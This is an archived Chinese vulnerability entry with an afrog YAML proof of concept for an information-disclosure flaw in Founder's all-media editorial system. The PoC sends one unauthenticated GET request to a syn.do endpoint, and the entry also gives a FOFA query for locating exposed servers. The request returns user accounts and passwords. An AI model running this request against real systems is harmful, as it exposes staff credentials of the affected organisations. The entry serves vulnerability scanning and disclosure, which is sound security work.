---
title: 'founder-syn-do-inclosure: 方正畅享全媒体采编系统敏感信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 方正
product: 方正畅享全媒体采编系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-syn-do-inclosure.yaml
biupoc_url: https://poc.biu.life/ti/Zh-EoSl_njQOjwBjh8Nt-N_vbbKErnSbTo0LJuFmPR1aiBbVwlQXn6ZET-qqB-pMKcwpUHqwUsBE96cazAl5nUCcmsiH-_7NXnPARc-a3o_GtJxnO8P6i_aoA18ft1iNIVyOIL52rhQ
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8syn.do%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3836006.html
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://blog.csdn.net/jd_cx/category_11589022.html
---

# founder-syn-do-inclosure: 方正畅享全媒体采编系统敏感信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Zh-EoSl_njQOjwBjh8Nt-N_vbbKErnSbTo0LJuFmPR1aiBbVwlQXn6ZET-qqB-pMKcwpUHqwUsBE96cazAl5nUCcmsiH-_7NXnPARc-a3o_GtJxnO8P6i_aoA18ft1iNIVyOIL52rhQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：方正畅享全媒体采编系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

方正电子在传媒行业30多年的技术深耕为基础，与媒体单位的融合进程无缝适配，助力媒体单位逐步破除采编部门自成一体的藩篱，破除传统媒体、新闻网站和新媒体采编发环节的壁垒，创新内部组织结构，建立采编分离、全媒体生产的运行机制方正全媒体采编系统敏感信息泄露、可获取账号和密码。fofa: app="FOUNDER-全媒体采编系统"

## PoC

```yaml
id: founder-syn-do-inclosure

info:
  name: 方正畅享全媒体采编系统敏感信息泄露
  author: zan8in
  severity: high
  verified: true
  description: |-
    方正电子在传媒行业30多年的技术深耕为基础，与媒体单位的融合进程无缝适配，助力媒体单位逐步破除采编部门自成一体的藩篱，破除传统媒体、新闻网站和新媒体采编发环节的壁垒，创新内部组织结构，建立采编分离、全媒体生产的运行机制方正全媒体采编系统敏感信息泄露、可获取账号和密码。
    fofa: app="FOUNDER-全媒体采编系统"
  tags: 方正,方正全媒体采编系统,founder,inclosure
  created: 2025/03/10

rules:
  r0:
    request:
      method: GET
      path: /newsedit/assess/syn.do?type=org
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'usercode') && 
      response.body.bcontains(b'username') && 
      response.body.bcontains(b'handesetnumber') && 
      response.body.bcontains(b'userpassword')
expression: r0()
```

独立文件：[`pocs/2025/2025_founder-syn-do-inclosure-方正畅享全媒体采编系统敏感信息泄露.yaml`](../../pocs/2025/2025_founder-syn-do-inclosure-方正畅享全媒体采编系统敏感信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/founder-syn-do-inclosure.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8syn.do%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2828119.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FreportCenter.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E6%96%B9%E6%AD%A3%E5%85%A8%E5%AA%92%E4%BD%93/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9FaddOrUpdateOrg%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://github.com/adminlove520/pocWiki/blob/main/%E6%96%B9%E6%AD%A3%E7%95%85%E4%BA%AB%E5%85%A8%E5%AA%92%E4%BD%93%E6%96%B0%E9%97%BB%E9%87%87%E7%BC%96%E7%B3%BB%E7%BB%9Fbinary.do%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3836006.html
- https://www.gitlink.org.cn/dnrops/2024-HW-PocLib
- https://blog.csdn.net/jd_cx/category_11589022.html
